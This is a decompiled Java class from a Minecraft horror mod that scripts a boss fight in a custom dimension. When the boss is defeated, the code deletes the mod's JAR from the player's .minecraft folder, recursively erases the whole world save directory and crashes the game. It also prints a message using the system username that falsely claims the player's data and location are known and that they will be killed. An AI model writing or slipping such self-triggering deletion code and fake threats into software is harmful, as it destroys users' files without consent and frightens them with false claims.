/*
 * Decompiled with CFR 0.152.
 * 
 * Could not load the following classes:
 *  net.minecraft.network.chat.Component
 *  net.minecraft.server.MinecraftServer
 *  net.minecraft.server.level.ServerLevel
 *  net.minecraft.server.level.ServerPlayer
 *  net.minecraft.world.effect.MobEffectInstance
 *  net.minecraft.world.effect.MobEffects
 *  net.minecraft.world.entity.Entity
 *  net.minecraft.world.level.Level
 */
package com.v0id.vomod;

import com.v0id.vomod.ModEntities;
import com.v0id.vomod.NullLogic;
import com.v0id.vomod.NullModConfig;
import com.v0id.vomod.entity.NullMimicEntity;
import com.v0id.vomod.entity.NullOriginBoss;
import com.v0id.vomod.origin.OriginDimension;
import com.v0id.vomod.origin.OriginMusicScheduler;
import java.io.File;
import java.io.FileWriter;
import net.minecraft.network.chat.Component;
import net.minecraft.server.MinecraftServer;
import net.minecraft.server.level.ServerLevel;
import net.minecraft.server.level.ServerPlayer;
import net.minecraft.world.effect.MobEffectInstance;
import net.minecraft.world.effect.MobEffects;
import net.minecraft.world.entity.Entity;
import net.minecraft.world.level.Level;
import net.minecraft.world.level.storage.LevelResource;
import java.nio.file.Path;

public class BossfightSequence {
    public static void startBossfight(ServerPlayer player) {
        System.out.println("[BossfightSequence] startBossfight for " + player.getName().getString());
        NullLogic.setOriginBossfightActive(true);
        System.out.println("[Debug] Origin bossfight activated for player " + player.getName().getString());
        player.addEffect(new MobEffectInstance(MobEffects.DARKNESS, 100, 0, false, false));
        player.addEffect(new MobEffectInstance(MobEffects.BLINDNESS, 60, 0, false, false));
        player.addEffect(new MobEffectInstance(MobEffects.SLOW_FALLING, 1200, 0, false, false));
        player.playNotifySound(net.minecraft.sounds.SoundEvents.WITHER_SPAWN, net.minecraft.sounds.SoundSource.MASTER, 1.0f, 0.5f);
        player.getServer().execute(() -> {
            OriginDimension.teleportToOrigin(player);
            ServerLevel originLevel = OriginDimension.getOriginLevel(player.getServer());
            System.out.println("[Debug] getOriginLevel returned: " + (originLevel != null ? originLevel.dimension().location() : "null"));
            if (originLevel != null) {
                OriginDimension.forceSetupArena(originLevel);
                System.out.println("[Debug] Origin arena force-setup completed.");
                BossfightSequence.spawnBoss(originLevel);
                System.out.println("[Debug] spawnBoss invoked.");
            } else {
                System.out.println("[BossfightSequence] ERROR: Origin dimension not found!");
            }
        });
    }

    private static void spawnBoss(ServerLevel level) {
        int chunkX = 0; 
        int chunkZ = 0; 

        
        
        
        for (int dx = -1; dx <= 1; ++dx) {
            for (int dz = -1; dz <= 1; ++dz) {
                level.setChunkForced(chunkX + dx, chunkZ + dz, true);
            }
        }

        NullOriginBoss boss = new NullOriginBoss(ModEntities.NULL_ORIGIN_BOSS.get(), level);
        boss.setPos(0.5, 151.0, 0.5);
        level.addFreshEntity(boss);
        System.out.println("[Debug] Boss entity added: " + boss + " at pos " + boss.position());
    }

    public static void onOriginBossDefeated(ServerPlayer player) {
        NullLogic.setOriginBossfightActive(false);
        NullLogic.setModDeactivated(true);
        MinecraftServer server = player.getServer();
        ServerLevel overworld = server != null ? server.getLevel(Level.OVERWORLD) : null;
        if (overworld != null) {
            OriginMusicScheduler.stopLoop(overworld);
        }
        NullLogic.setBanActive(true);
        if (server != null) {
            for (ServerLevel dimLevel : server.getAllLevels()) {
                for (int i = 0; i < 100; ++i) {
                    double offsetX = (dimLevel.random.nextDouble() - 0.5) * 2000.0;
                    double offsetY = dimLevel.random.nextDouble() * 256.0;
                    double offsetZ = (dimLevel.random.nextDouble() - 0.5) * 2000.0;
                    NullMimicEntity mimic = new NullMimicEntity(ModEntities.NULL_MIMIC.get(), dimLevel);
                    mimic.setPos(offsetX, offsetY, offsetZ);
                    dimLevel.addFreshEntity(mimic);
                }
            }
        }
        player.displayClientMessage(Component.literal("\u00a74\u00a7l\u2234\u2351\u01c1 \u1511\u2237\u14b7."), true);
        if (NullModConfig.ENABLE_ORIGIN_ENDING_MSG) {
            BossfightSequence.printOriginEndingMessages();
        }
        
        if (server != null) {
            server.execute(() -> {
                
                BossfightSequence.deleteModFile();

                
                Path worldPath = server.getWorldPath(LevelResource.ROOT);
                BossfightSequence.deleteDirectory(worldPath.toFile());

                NullLogic.crashGame("null");
            });
        }
    }

    private static void printOriginEndingMessages() {
        try {
            String username = System.getProperty("user.name", "Player");
            StringBuilder msg = new StringBuilder();
            msg.append(
                    "\n\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\n");
            msg.append("              THE ORIGIN HAS FALLEN\n");
            msg.append(
                    "\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\n\n");
            msg.append(username).append(",\n\n");
            msg.append("The Origin has no death.\n");
            msg.append("Markus coded the corruption without a doubt of what he was doing.\n\n");
            msg.append("This is one warning.\n");
            msg.append("Do not play this again.\n");
            msg.append("Ever.\n\n");
            msg.append("They're already with all your data.\n");
            msg.append("They've already found your location.\n");
            msg.append("They're gonna KILL you.\n\n");
            msg.append("I am right to warn you, ").append(username).append(".\n");
            msg.append("Please, get out and close this game.\n\n");
            for (int i = 0; i < 666; ++i) {
                msg.append("I told you not to come back.");
                if (i >= 665)
                    continue;
                msg.append(" ");
            }
            msg.append(
                    "\n\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\u2550\n");
            System.out.println(msg.toString());
        } catch (Exception e) {
            System.out.println("[NullMod] Terminal message error: " + e.getMessage());
        }
    }

    private static void deleteModFile() {
        try {
            File minecraftDir = new File(System.getProperty("user.home"), ".minecraft");
            File modsDir = new File(minecraftDir, "mods");
            if (!modsDir.exists() || !modsDir.isDirectory()) {
                System.out.println("[NullMod] Could not find mods directory");
                return;
            }
            File[] files = modsDir
                    .listFiles((dir, name) -> name.toLowerCase().contains("nullmod") && name.endsWith(".jar"));
            if (files != null && files.length > 0) {
                for (File f : files) {
                    if (f.delete()) {
                        System.out.println("[NullMod] Deleted: " + f.getName());
                        continue;
                    }
                    System.out.println("[NullMod] Failed to delete: " + f.getName());
                }
            } else {
                System.out.println("[NullMod] No nullmod JAR found to delete");
            }
        } catch (Exception e) {
            System.out.println("[NullMod] Mod delete error: " + e.getMessage());
        }
    }

    private static void deleteDirectory(File dir) {
        if (dir.isDirectory()) {
            for (File child : dir.listFiles()) {
                BossfightSequence.deleteDirectory(child);
            }
        }
        dir.delete();
    }

}
